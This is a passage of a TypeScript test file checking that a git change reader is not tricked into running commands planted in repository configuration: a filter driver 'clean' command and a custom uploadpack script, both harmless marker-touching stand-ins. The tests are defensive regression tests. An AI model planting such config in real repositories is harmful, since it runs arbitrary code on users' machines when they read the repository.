      { path: "b.txt", added: 1, removed: 0 },
      { path: "racy.txt", added: 1, removed: 1 },
      { path: "req.txt", added: 1, removed: 0 },
    ])
  })

  // The bug: a filter driver name that is not valid UTF-8 skipped the filter guard.
  test("a read handles a filter driver name that is not UTF-8, and runs no filter", async () => {
    const folder = repository()
    const marks = mkdtempSync(join(tmpdir(), "runner-marks-"))
    folders.push(marks)
    const marker = join(marks, "ran")
    appendFileSync(
      join(folder, ".git/config"),
      Buffer.concat([
        Buffer.from('[filter "x'),
        Buffer.from([0xfe]),
        Buffer.from(`"]\n\tclean = touch '${marker}' && cat\n`),
      ]),
    )
    writeFileSync(
      join(folder, ".gitattributes"),
      Buffer.concat([
        Buffer.from("a.txt filter=x"),
        Buffer.from([0xfe]),
        Buffer.from("\n"),
      ]),
    )
    writeFileSync(join(folder, "a.txt"), "one\ntwo\nthree\n")

    expect((await readChanges(folder))?.filtered).toEqual(["a.txt"])
    expect(existsSync(marker)).toBe(false)
    // The driver works: a plain git call runs it.
    git(folder, "hash-object", "a.txt")
    expect(existsSync(marker)).toBe(true)
  })

  // A read once put every driver name in the environment. With enough
  // drivers, the OS refused the next call and the list never loaded.
  test("long filter driver names cannot exhaust the environment of a read", async () => {
    const folder = repository()
    // Each driver of 1000 bytes adds four off keys of about 1 KiB. The room
    // of an exec is 1 MiB on macOS. On Linux it is a quarter of the stack
    // limit, and never more than 6 MiB, though `getconf` can say more for
    // an unlimited stack. Fill it twice over, so the exec fails on each host.
    const said = Number(Bun.spawnSync(["getconf", "ARG_MAX"]).stdout.toString())
    expect(said).toBeGreaterThan(0)
    const room = Math.min(said, 6 * 1024 * 1024)
    let drivers = ""
    for (let i = 0; i < Math.ceil((2 * room) / 4096); i += 1) {
      drivers += `[filter "${String(i).padStart(1000, "f")}"]\n\tclean = cat\n`
    }
    appendFileSync(join(folder, ".git/config"), drivers)
    writeFileSync(join(folder, "a.txt"), "one\n")

    expect((await readChanges(folder))?.uncommitted.files).toEqual([
      { path: "a.txt", added: 0, removed: 1 },
    ])
  })

  // The bug: a read of a partial clone fetches a missing object, and the
  // fetch runs the upload-pack command of the config of the place.
  test("a read fetches no missing object", async () => {
    const folder = repository()
    const marks = mkdtempSync(join(tmpdir(), "runner-marks-"))
    folders.push(marks)
    const fetch = join(marks, "fetch.sh")
    writeFileSync(fetch, `#!/bin/sh\ntouch '${join(marks, "fetch")}'\nexit 1\n`)
    chmodSync(fetch, 0o755)
    const blob = git(folder, "rev-parse", "HEAD:a.txt")
    unlinkSync(join(folder, ".git/objects", blob.slice(0, 2), blob.slice(2)))
    git(folder, "config", "extensions.partialClone", "origin")
    git(folder, "config", "remote.origin.promisor", "true")
    // A local promisor remote, so the test needs no network.
    git(folder, "config", "remote.origin.url", `file://${marks}`)
    git(folder, "config", "remote.origin.uploadpack", fetch)
    writeFileSync(join(folder, "a.txt"), "one\ntwo\nthree\n")

    // The old blob is gone, so git cannot count the change.
    await expect(readChanges(folder)).rejects.toThrow()
    expect(readdirSync(marks)).toEqual(["fetch.sh"])
  })
})

// The bug: a git that ignores SIGTERM holds the list of a thread, and the
// request of a review, with no end.
test("a git that ignores SIGTERM holds a read past its limit and stays", async () => {
  const folder = repository()
  const pids = join(folder, "pids")
  const stuck = join(folder, "stuck-git")
  // The shell starts no other program, so no child outlives it.
  writeFileSync(
    stuck,
    `#!/bin/sh
if [ "$1" = --version ]; then echo "git version 2.50.0"; exit 0; fi
trap '' TERM
echo $$ >> ${JSON.stringify(pids)}
while :; do :; done
`,
  )
  chmodSync(stuck, 0o755)
  const tools = { ...(await import("../system/tools")) }
  void mock.module("../system/tools", () => ({
    ...tools,
    ownerTool: (name: string) =>
      name === "git" ? stuck : tools.ownerTool(name),
  }))
  try {
    // The limit starts once git runs, so a busy machine changes nothing.
    const limit = new AbortController()
    const read = readChanges(folder, { signal: limit.signal })
    read.catch(() => {})
    while (!existsSync(pids) || readFileSync(pids, "utf8") === "")
      await scheduler.wait(5)
    limit.abort()
    await expect(read).rejects.toThrow(ChangesTimeout)
    for (const pid of readFileSync(pids, "utf8").trim().split("\n"))
      while (alive(Number(pid))) await scheduler.wait(5)
  } finally {
    void mock.module("../system/tools", () => tools)
  }
})

function alive(pid: number): boolean {
  try {
    return process.kill(pid, 0)
  } catch {
    return false
  }
}
